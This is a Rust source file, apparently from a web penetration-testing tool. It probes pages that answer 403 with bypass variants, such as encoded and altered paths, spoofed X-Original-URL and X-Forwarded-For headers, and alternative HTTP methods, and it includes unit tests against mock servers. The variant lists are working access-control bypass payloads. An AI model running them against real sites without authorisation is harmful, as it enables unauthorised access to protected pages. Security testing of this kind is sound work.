//! 401/403 bypass testing, in the manner of Burp's 403 Bypasser extension
//! and byp4xx: a forbidden page is asked for again with path spellings
//! (`/%2e/admin`, `/admin/.`, `//admin//`, `/admin;/`, case changes),
//! override headers (`X-Original-URL`, `X-Forwarded-For: 127.0.0.1`, ...)
//! and other methods, and each variant that gets a different, successful
//! answer is reported. An answer that is only the home page or the request
//! sent back does not count.
//!
//! Shared by `webprobe-headless bypass`, the `bypass_forbidden` agent tool
//! and the desktop's "Try 403 bypasses" site-map action.

use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};

use crate::discovery::Sender;

/// One request variant.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Variant {
    pub label: String,
    pub method: String,
    pub path: String,
    pub headers: Vec<(String, String)>,
}

#[derive(Clone, Debug, serde::Serialize)]
pub struct Bypass {
    pub technique: String,
    pub status: u16,
    pub length: usize,
    #[serde(skip)]
    pub request: Vec<u8>,
    #[serde(skip)]
    pub response: Vec<u8>,
}

#[derive(Clone, Debug)]
pub struct BypassRun {
    pub baseline_status: u16,
    pub found: Vec<Bypass>,
    pub sent: usize,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct BypassError(pub String);

impl std::fmt::Display for BypassError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(&self.0)
    }
}

/// The variants for `path` (absolute, may carry a query). `PUT` and `PATCH`
/// only with `write_methods`: with their empty body they empty the resource
/// on a server that takes them.
pub fn variants(path: &str, write_methods: bool) -> Vec<Variant> {
    let (p, q) = match path.split_once('?') {
        Some((p, q)) => (p.to_string(), format!("?{q}")),
        None => (path.to_string(), String::new()),
    };
    let trimmed = p.trim_end_matches('/');
    let trimmed = if trimmed.is_empty() { "/" } else { trimmed };
    let (dir, last) = match trimmed.rsplit_once('/') {
        Some((d, l)) => (d.to_string(), l.to_string()),
        None => (String::new(), trimmed.to_string()),
    };
    let get = |label: &str, path: String| Variant {
        label: label.to_string(),
        method: "GET".into(),
        path,
        headers: Vec::new(),
    };
    let mut v = Vec::new();
    // Path spellings.
    let spell: Vec<(&str, String)> = vec![
        ("trailing slash", format!("{trimmed}/{q}")),
        ("trailing /.", format!("{trimmed}/.{q}")),
        (
            "double slashes",
            format!("/{}//{q}", trimmed.trim_start_matches('/')),
        ),
        ("leading //", format!("/{trimmed}{q}")),
        ("/./ before the name", format!("{dir}/./{last}{q}")),
        ("/%2e/ before the name", format!("{dir}/%2e/{last}{q}")),
        (
            "encoded name start",
            format!(
                "{dir}/%{:02X}{}{q}",
                last.bytes().next().unwrap_or(b'a'),
                last.get(1..).unwrap_or("")
            ),
        ),
        ("..; segment", format!("{dir}/..;/{last}{q}")),
        (";/ suffix", format!("{trimmed};/{q}")),
        ("%20 suffix", format!("{trimmed}%20{q}")),
        ("%09 suffix", format!("{trimmed}%09{q}")),
        (
            "? suffix",
            format!("{trimmed}?{}", q.trim_start_matches('?')),
        ),
        ("# suffix", format!("{trimmed}%23{q}")),
        (".json suffix", format!("{trimmed}.json{q}")),
        ("/* suffix", format!("{trimmed}/*{q}")),
        ("upper case", format!("{dir}/{}{q}", last.to_uppercase())),
        (
            "%2f before the name",
            if dir.is_empty() {
                format!("/%2f{last}{q}")
            } else {
                format!("{dir}%2f{last}{q}")
            },
        ),
    ];
    let mut seen = std::collections::BTreeSet::new();
    seen.insert(path.to_string());
    for (label, pth) in spell {
        if pth.starts_with('/') && seen.insert(pth.clone()) {
            v.push(get(label, pth));
        }
    }
    // Override headers.
    let h = |label: &str, path: &str, hs: &[(&str, &str)]| Variant {
        label: label.to_string(),
        method: "GET".into(),
        path: path.to_string(),
        headers: hs
            .iter()
            .map(|(k, v)| (k.to_string(), v.to_string()))
            .collect(),
    };
    v.push(h(
        "X-Original-URL",
        &format!("/{q}"),
        &[("X-Original-URL", &p)],
    ));
    v.push(h(
        "X-Rewrite-URL",
        &format!("/{q}"),
        &[("X-Rewrite-URL", &p)],
    ));
    for (name, value) in [
        ("X-Forwarded-For", "127.0.0.1"),
        ("X-Real-IP", "127.0.0.1"),
        ("X-Originating-IP", "127.0.0.1"),
        ("X-Remote-IP", "127.0.0.1"),
        ("X-Remote-Addr", "127.0.0.1"),
        ("X-Client-IP", "127.0.0.1"),
        ("True-Client-IP", "127.0.0.1"),
        ("Forwarded", "for=127.0.0.1"),
        ("X-Forwarded-Host", "localhost"),
        ("X-Host", "localhost"),
        ("X-Custom-IP-Authorization", "127.0.0.1"),
        ("Referer", "/"),
    ] {
        v.push(h(&format!("{name}: {value}"), path, &[(name, value)]));
    }
    // Methods.
    for m in ["POST", "HEAD", "OPTIONS", "PUT", "PATCH", "TRACE"] {
        if matches!(m, "PUT" | "PATCH") && !write_methods {
            continue;
        }
        v.push(Variant {
            label: format!("method {m}"),
            method: m.into(),
            path: path.to_string(),
            headers: if m == "POST" || m == "PUT" || m == "PATCH" {
                vec![("Content-Length".into(), "0".into())]
            } else {
                Vec::new()
            },
        });
    }
    v.push(h(
        "X-HTTP-Method-Override: GET on POST",
        path,
        &[("X-HTTP-Method-Override", "GET"), ("Content-Length", "0")],
    ));
    if let Some(last) = v.last_mut() {
        last.method = "POST".into();
    }
    v
}

fn build(authority: &str, base_headers: &[(String, String)], v: &Variant) -> Vec<u8> {
    let mut out = format!("{} {} HTTP/1.1\r\nHost: {authority}\r\n", v.method, v.path);
    for (k, val) in base_headers {
        if !v.headers.iter().any(|(n, _)| n.eq_ignore_ascii_case(k)) {
            out.push_str(&format!("{k}: {val}\r\n"));
        }
    }
    for (k, val) in &v.headers {
        out.push_str(&format!("{k}: {val}\r\n"));
    }
    out.push_str("Connection: close\r\n\r\n");
    out.into_bytes()
}

fn status_len(resp: &[u8]) -> (u16, usize) {
    let line = resp.split(|b| *b == b'\n').next().unwrap_or(&[]);
    let status = String::from_utf8_lossy(line)
        .split_whitespace()
        .nth(1)
        .and_then(|s| s.parse().ok())
        .unwrap_or(0);
    let head = webprobe_support::util::find_head_end(resp).unwrap_or(resp.len());
    (status, resp.len() - head)
}

fn body_of(resp: &[u8]) -> &[u8] {
    let head = webprobe_support::util::find_head_end(resp).unwrap_or(resp.len());
    &resp[head..]
}

/// Whether the answer to a `TRACE` is the request sent back, which says
/// nothing about the page.
fn is_trace_echo(resp: &[u8]) -> bool {
    let body = body_of(resp);
    let head = String::from_utf8_lossy(&resp[..resp.len() - body.len()]).to_ascii_lowercase();
    body.starts_with(b"TRACE ") || head.contains("message/http")
}

/// The home page, asked for twice: what the variants that ask for `/` and
/// name the forbidden page in a header get from a server that ignores the
/// header.
struct Home(Vec<u8>, Vec<u8>);

impl Home {
    fn is(&self, resp: &[u8]) -> bool {
        let (first, second) = (status_len(&self.0), status_len(&self.1));
        let (status, len) = status_len(resp);
        if first.0 == second.0 && body_of(&self.0) == body_of(&self.1) {
            return status == first.0 && body_of(resp) == body_of(&self.0);
        }
        // A page that is never the same twice is known by its size.
        [first, second]
            .iter()
            .any(|(s, l)| status == *s && len.abs_diff(*l) <= l / 20 + 16)
    }
}

/// Try the variants of `path` on the server `send` reaches. `extra` are
/// headers every request carries (a session cookie, say); `write_methods` is
/// for [`variants`].
pub fn run(
    authority: &str,
    path: &str,
    extra: &[(String, String)],
    write_methods: bool,
    send: &Sender,
    stop: &AtomicBool,
) -> Result<BypassRun, BypassError> {
    let mut base_headers = vec![(
        "User-Agent".to_string(),
        "Mozilla/5.0 (WebProbe)".to_string(),
    )];
    base_headers.extend(extra.iter().cloned());
    let base = Variant {
        label: "baseline".into(),
        method: "GET".into(),
        path: path.to_string(),
        headers: Vec::new(),
    };
    let resp = send(&build(authority, &base_headers, &base))
        .map_err(|e| BypassError(format!("baseline request failed: {e}")))?;
    let (bstatus, blen) = status_len(&resp);
    // A made-up path shows what "not found" looks like, so a variant that
    // only reaches a generic page is not taken for a bypass.
    let nf = Variant {
        path: format!(
            "/wp{}notfound",
            webprobe_support::util::now_secs() % 100_000
        ),
        ..base.clone()
    };
    let nf = send(&build(authority, &base_headers, &nf))
        .map(|r| status_len(&r))
        .unwrap_or((0, 0));
    let query = path
        .split_once('?')
        .map_or(String::new(), |(_, q)| format!("?{q}"));
    let home_path = format!("/{query}");
    let home = Variant {
        path: home_path.clone(),
        ..base.clone()
    };
    let home = build(authority, &base_headers, &home);
    let home = match (send(&home), send(&home)) {
        (Ok(first), Ok(second)) => Some(Home(first, second)),
        _ => None,
    };
    let list = variants(path, write_methods);
    let next = AtomicUsize::new(0);
    let sent = AtomicUsize::new(4);
    let found = webprobe_support::sync::Mutex::new(Vec::new());
    std::thread::scope(|s| {
        for _ in 0..8 {
            s.spawn(|| {
                let _tool = crate::net::tool_scope("Target");
                loop {
                    if stop.load(Ordering::Relaxed) {
                        break;
                    }
                    let i = next.fetch_add(1, Ordering::SeqCst);
                    let Some(v) = list.get(i) else { break };
                    let req = build(authority, &base_headers, v);
                    sent.fetch_add(1, Ordering::SeqCst);
                    let Ok(resp) = send(&req) else { continue };
                    let (status, len) = status_len(&resp);
                    let success =
                        (200..300).contains(&status) && v.method != "OPTIONS" && v.method != "HEAD";
                    let differs = status != bstatus || len.abs_diff(blen) > blen / 10 + 16;
                    let generic = status == nf.0 && len.abs_diff(nf.1) <= nf.1 / 20 + 16;
                    // Without a home page to compare with, an answer to `/`
                    // shows nothing.
                    let ignored = v.path == home_path
                        && path != home_path
                        && home.as_ref().is_none_or(|home| home.is(&resp));
                    let echo = v.method == "TRACE" && is_trace_echo(&resp);
                    if success && differs && !generic && !ignored && !echo {
                        found.lock().push(Bypass {
                            technique: v.label.clone(),
                            status,
                            length: len,
                            request: req,
                            response: resp,
                        });
                    }
                }
            });
        }
    });
    let mut found = found.into_inner();
    found.sort_by(|a, b| a.technique.cmp(&b.technique));
    Ok(BypassRun {
        baseline_status: bstatus,
        found,
        sent: sent.load(Ordering::SeqCst),
    })
}

/// [`run`] for `url` over the engine's upstream stack.
pub fn run_on(
    shared: std::sync::Arc<crate::net::Shared>,
    url: &str,
    extra: &[(String, String)],
    write_methods: bool,
    stop: &AtomicBool,
) -> Result<BypassRun, BypassError> {
    let (scheme, rest) = url
        .split_once("://")
        .ok_or_else(|| BypassError(format!("not a URL: {url}")))?;
    let (authority, path) = match rest.find('/') {
        Some(i) => (&rest[..i], &rest[i..]),
        None => (rest, "/"),
    };
    let (https, host, port, _) = crate::discovery::parse_origin(&format!("{scheme}://{authority}"))
        .ok_or_else(|| BypassError(format!("not a URL: {url}")))?;
    let send = crate::discovery::sender_for(shared, https, host, port);
    run(authority, path, extra, write_methods, &send, stop)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::Arc;

    fn line(req: &[u8]) -> (String, String) {
        let t = String::from_utf8_lossy(req);
        let mut it = t.split_whitespace();
        (
            it.next().unwrap_or("").to_string(),
            it.next().unwrap_or("").to_string(),
        )
    }

    /// /admin is forbidden, but a front end that matches the path exactly
    /// lets `/admin/.` through, and the app trusts X-Original-URL.
    fn server() -> Sender {
        Arc::new(|req: &[u8]| {
            let text = String::from_utf8_lossy(req).to_string();
            let (_, path) = line(req);
            let orig = text
                .lines()
                .find_map(|l| l.strip_prefix("X-Original-URL: ").map(str::to_string));
            let (status, body) = if path == "/admin" || path == "/admin/" {
                ("403 Forbidden", "forbidden".to_string())
            } else if path == "/admin/." || orig.as_deref() == Some("/admin") {
                ("200 OK", "<h1>Admin panel</h1><p>users: 42</p>".to_string())
            } else {
                ("404 Not Found", "not found".to_string())
            };
            Ok(format!(
                "HTTP/1.1 {status}\r\nContent-Length: {}\r\n\r\n{body}",
                body.len()
            )
            .into_bytes())
        })
    }

    #[test]
    fn finds_the_bypasses_and_nothing_else() {
        let stop = AtomicBool::new(false);
        let got = run("h", "/admin", &[], false, &server(), &stop).unwrap();
        assert_eq!(got.baseline_status, 403);
        let t: Vec<&str> = got.found.iter().map(|b| b.technique.as_str()).collect();
        assert_eq!(t, vec!["X-Original-URL", "trailing /."], "{t:?}");
        assert_eq!(got.sent, 4 + variants("/admin", false).len());
    }

    /// `/` answers 200 whatever the headers say, `/admin` is forbidden with
    /// every method but `TRACE`, which sends the request back.
    fn deaf_server(changing: bool) -> Sender {
        let count = AtomicUsize::new(0);
        Arc::new(move |req: &[u8]| {
            let (method, path) = line(req);
            let n = count.fetch_add(1, Ordering::SeqCst);
            let mark = if changing { n } else { 0 };
            let (status, body) = match (method.as_str(), path.as_str()) {
                ("TRACE", _) => ("200 OK", String::from_utf8_lossy(req).to_string()),
                (_, "/" | "/?a=1") => ("200 OK", format!("{mark:04}{}", "home ".repeat(200))),
                (_, "/admin" | "/admin?a=1") => ("403 Forbidden", "forbidden".to_string()),
                _ => ("404 Not Found", "not found".to_string()),
            };
            Ok(format!("HTTP/1.1 {status}\r\n\r\n{body}").into_bytes())
        })
    }

    #[test]
    fn the_home_page_and_a_trace_echo_are_no_bypass() {
        for changing in [false, true] {
            for path in ["/admin", "/admin?a=1"] {
                let stop = AtomicBool::new(false);
                let got = run("h", path, &[], false, &deaf_server(changing), &stop).unwrap();
                let found: Vec<&str> = got.found.iter().map(|b| b.technique.as_str()).collect();
                assert!(found.is_empty(), "{path}: {found:?}");
            }
        }
    }

    /// The page behind the header is as long as the home page: only the text
    /// tells them apart.
    #[test]
    fn a_page_as_long_as_the_home_page_is_still_a_bypass() {
        let send: Sender = Arc::new(|req: &[u8]| {
            let named = String::from_utf8_lossy(req).contains("X-Rewrite-URL: /admin");
            let (status, body) = match line(req).1.as_str() {
                "/" if named => ("200 OK", "admin".repeat(100)),
                "/" => ("200 OK", "home!".repeat(100)),
                _ => ("403 Forbidden", "forbidden".to_string()),
            };
            Ok(format!("HTTP/1.1 {status}\r\n\r\n{body}").into_bytes())
        });
        let got = run("h", "/admin", &[], false, &send, &AtomicBool::new(false)).unwrap();
        let found: Vec<&str> = got.found.iter().map(|b| b.technique.as_str()).collect();
        assert_eq!(found, ["X-Rewrite-URL"]);
    }

    #[test]
    fn put_and_patch_are_sent_only_when_asked_for() {
        let writes = |on: bool| {
            (variants("/admin", on).iter())
                .filter(|v| matches!(v.method.as_str(), "PUT" | "PATCH"))
                .count()
        };
        assert_eq!((writes(false), writes(true)), (0, 2));
    }

    #[test]
    fn variants_cover_paths_headers_and_methods() {
        let v = variants("/api/admin?x=1", true);
        let paths: Vec<&str> = v.iter().map(|v| v.path.as_str()).collect();
        for p in [
            "/api/admin/.?x=1",
            "/api/%2e/admin?x=1",
            "/api/..;/admin?x=1",
            "/api/ADMIN?x=1",
            "//api/admin?x=1",
        ] {
            assert!(paths.contains(&p), "{p} in {paths:?}");
        }
        assert!(v.iter().any(|v| {
            v.headers
                .iter()
                .any(|(k, val)| k == "X-Original-URL" && val == "/api/admin")
        }));
        assert!(v.iter().any(|v| v.method == "TRACE"));
        let names: std::collections::BTreeSet<&str> = v.iter().map(|v| v.label.as_str()).collect();
        assert_eq!(names.len(), v.len(), "labels are unique");
    }
}
